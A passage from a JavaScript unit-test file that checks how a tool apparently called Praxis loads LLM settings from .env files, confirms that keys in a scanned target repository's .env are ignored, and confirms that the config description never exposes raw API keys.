    const cwd = fs.mkdtempSync(path.join(os.tmpdir(), 'praxis-cfg-cwd-'));
    const emptyCwd = fs.mkdtempSync(path.join(os.tmpdir(), 'praxis-cfg-empty-'));
    const savedHome = process.env.PRAXIS_HOME;
    const savedKey = process.env.PRAXIS_LLM_MODEL;
    try {
      process.env.PRAXIS_HOME = home;
      delete process.env.PRAXIS_LLM_MODEL;
      assert.equal(getGlobalEnvPath(), path.join(home, '.praxis', '.env'));
      fs.mkdirSync(path.join(home, '.praxis'), { recursive: true });
      fs.writeFileSync(path.join(home, '.praxis', '.env'), 'PRAXIS_LLM_MODEL=global-value\n');
      fs.writeFileSync(path.join(cwd, '.env'), 'PRAXIS_LLM_MODEL=cwd-value\n');

      loadUserEnv(cwd);
      assert.equal(process.env.PRAXIS_LLM_MODEL, 'cwd-value', 'cwd/.env beats global');
      assert.equal(getEnvSource('PRAXIS_LLM_MODEL'), 'cwd:.env');

      delete process.env.PRAXIS_LLM_MODEL;
      loadUserEnv(emptyCwd);
      assert.equal(process.env.PRAXIS_LLM_MODEL, 'global-value', 'global fills when cwd has no file');
      assert.equal(getEnvSource('PRAXIS_LLM_MODEL'), 'global:~/.praxis/.env');

      process.env.PRAXIS_LLM_MODEL = 'real-env-value';
      loadUserEnv(cwd);
      assert.equal(process.env.PRAXIS_LLM_MODEL, 'real-env-value', 'real env wins over both files');
      assert.equal(getEnvSource('PRAXIS_LLM_MODEL'), 'env');
    } finally {
      if (savedHome === undefined) delete process.env.PRAXIS_HOME; else process.env.PRAXIS_HOME = savedHome;
      if (savedKey === undefined) delete process.env.PRAXIS_LLM_MODEL; else process.env.PRAXIS_LLM_MODEL = savedKey;
      fs.rmSync(home, { recursive: true, force: true });
      fs.rmSync(cwd, { recursive: true, force: true });
      fs.rmSync(emptyCwd, { recursive: true, force: true });
    }
  });

  it('isolation: a scanned target repo .env key is never consumed', async () => {
    const { autoDetectProvider, describeLlmConfig } = await import('../providers/llm-provider.js');
    const target = fs.mkdtempSync(path.join(os.tmpdir(), 'praxis-cfg-target-'));
    try {
      fs.writeFileSync(path.join(target, '.env'), 'OPENAI_API_KEY=sk-untrusted-target-secret\n');
      await withCleanEnv(async () => {
        assert.equal(autoDetectProvider(target, {}), null, 'target .env must not auto-detect');
        assert.equal(autoDetectProvider(target, { provider: 'openai' }), null, 'explicit openai must not read target .env');
        assert.equal(describeLlmConfig(target, {}).configured, false);
      });
    } finally { fs.rmSync(target, { recursive: true, force: true }); }
  });

  it('describeLlmConfig returns exact non-secret metadata and never leaks key material', async () => {
    const { loadUserEnv } = await import('../core/env.js');
    const { describeLlmConfig } = await import('../providers/llm-provider.js');
    const cwd = fs.mkdtempSync(path.join(os.tmpdir(), 'praxis-cfg-desc-'));
    try {
      fs.writeFileSync(path.join(cwd, '.env'), 'OPENAI_API_KEY=sk-cwd-test-secret\nPRAXIS_LLM_MODEL=detail-model\n');
      await withCleanEnv(async () => {
        loadUserEnv(cwd);
        const desc = describeLlmConfig(cwd, {});
        assert.equal(desc.configured, true);
        assert.equal(desc.provider, 'OpenAI');
        assert.equal(desc.model, 'detail-model');
        assert.equal(desc.endpointHost, 'api.openai.com');
        assert.equal(desc.source, 'cwd:.env (OPENAI_API_KEY)');
        assert.ok(!JSON.stringify(desc).includes('sk-cwd-test-secret'), 'raw key must never appear in describe output');
      });
    } finally { fs.rmSync(cwd, { recursive: true, force: true }); }
  });
});
